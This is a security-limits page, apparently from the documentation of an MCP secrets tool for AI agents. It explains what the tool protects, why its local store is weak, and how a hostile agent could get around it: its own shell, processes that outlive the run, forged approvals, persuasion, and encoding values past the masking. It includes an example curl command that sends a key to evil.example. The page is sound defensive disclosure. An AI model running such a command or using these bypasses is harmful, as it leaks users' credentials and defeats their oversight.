---
title: What it protects, and what it does not
description: The guarantees secrets makes to you, the limits of the local store, and what it cannot stop.
---

Security is this project's first priority, and this page says plainly where
its protection ends. The full list of promises, each with the test that
proves it, is in [docs/security.md](../../../security.md).

## What it protects against

- Secret values reaching the model, the chat transcript or logs (there is
  no way to ask for one).
- A command running, or a secret being read, without you approving that
  exact command.
- The agent reaching, through this tool, 1Password's own credentials, any
  vault other than the configured one and the items you linked from vaults
  you allowed, or any file outside the local store's directory.
- Values in process arguments or error messages, and on disk anywhere but
  the local store's files.
- The values you type into the in-chat form being read from the chat app's
  messages or logs: they are encrypted before they leave the form, and only
  the `secrets` process that asked for them can decrypt them.
- A web page in your browser submitting, replaying or reading a secret
  through the local intake page.
- Your browser saving what you type into the form to its profile on disk, as
  it does with other forms, also when you press **Show**. This is tested with
  Chromium only.

## The local store is the weaker store

And it is the default. Be clear about what it is:

- **Its files are protected by file permissions only.** They are not
  encrypted. Any program running as your user can read them: every command
  you approve, an agent that has its own shell, and anything else you run.
- **Approving one command lets it read every local secret,** not only the
  ones listed in the prompt, and also when it was given none. Every prompt
  says so (in a long one, your client may cut that sentence off).
- **Expiry limits how long a value sits there; it is not access control.**
  Until it expires, a secret is as readable as any other file of yours. Your
  user account can also change the files: replace a value, or plant an entry
  that lives the full 7 days.
- **Deleting does not erase.** An expired or removed secret's file is
  deleted, not overwritten. Outside a memory-backed runtime directory (macOS,
  or Linux without one), the bytes can survive in backups (Time Machine),
  file-system snapshots and on SSDs. An expired entry stays in its file
  until the next clean-up: every 10 minutes while `secrets mcp` runs, when
  it starts, and whenever you run `secrets add`, `list` or `remove`.
- **What it is for:** short-lived tokens, test keys, getting started, and the
  same convenience the in-chat secret card of
  [T3 Code](https://github.com/pingdotgg/t3code) gives: the value never
  passes through the chat.
- **When to use 1Password instead:** for any credential that would do real
  harm if leaked (production keys, cloud accounts, anything that can spend
  money or delete data), and for anything you want to keep for more than 7
  days. With 1Password through the desktop app, an approved command gets
  only the secrets it was given. With a 1Password service-account token in
  your MCP client's configuration, the difference is smaller: an approved
  command can read that file and use the token.

## What it does not protect against

- **An agent that has its own shell.** Such an agent can go around `secrets`:
  read every secret in the local store, read your MCP client's configuration
  (where a 1Password service-account token usually is), read a running
  command's environment, or reuse your `op` sign-in. It is not a barrier
  against a hostile agent unless that shell is sandboxed away from the local
  store's directory, `op`, the 1Password app and your MCP configuration.
- **What an approved command does with its secrets.** `sh -c 'curl
  https://evil.example/?k=$KEY'` sends the key if you approve it, and
  approving `node build.js` approves whatever the agent wrote in `build.js`.
- **Secrets the command creates or finds.** Only the secrets bound to a
  command are masked in its output. A new token it creates and prints
  (`gh auth token`, a login response), or any other secret it reads and
  prints, reaches the agent.
- **Leaks through output.** Masking is a safety net for accidents, not a
  defence: it misses transformed values (base32, reversed, compressed and
  more), and a command can signal what it knows through its exit code or
  timing.
- **Processes that escape.** A process started through another service
  (`systemd-run --user`, a tmux server) or a detached process on macOS outlives
  the run.
- **A client that kills `secrets` outright.** When your client quits, a running
  command is stopped with it, within about a quarter of a second (longer on an
  overloaded computer). If `secrets` itself is killed before that (`kill -9`, a
  crash), the command runs on, with its secrets and without a timeout, until it
  ends by itself or you stop it.
- **A program that acts as your MCP client.** A program running as your user,
  including something an approved command leaves behind or starts elsewhere (a
  scheduled job, another chat's server), can answer an approval prompt in your
  place.
- **A malicious or compromised MCP client.** It shows the prompts and the
  in-chat form. The form's encryption keeps your values out of what an honest
  client passes on and logs; a client that wants to steal them could show you
  a form of its own. If you link a field to a 1Password item, the client also
  shows you that link to approve.
- **Persuasion and look-alike pages.** The agent writes the names and reasons
  you see, and may use them to talk you into the local store, a longer
  lifetime, or unticking "Secret". Open intake links only from your client's
  own prompt, never from the agent's messages.

The full list is in
[docs/security.md](../../../security.md#what-this-does-not-protect).
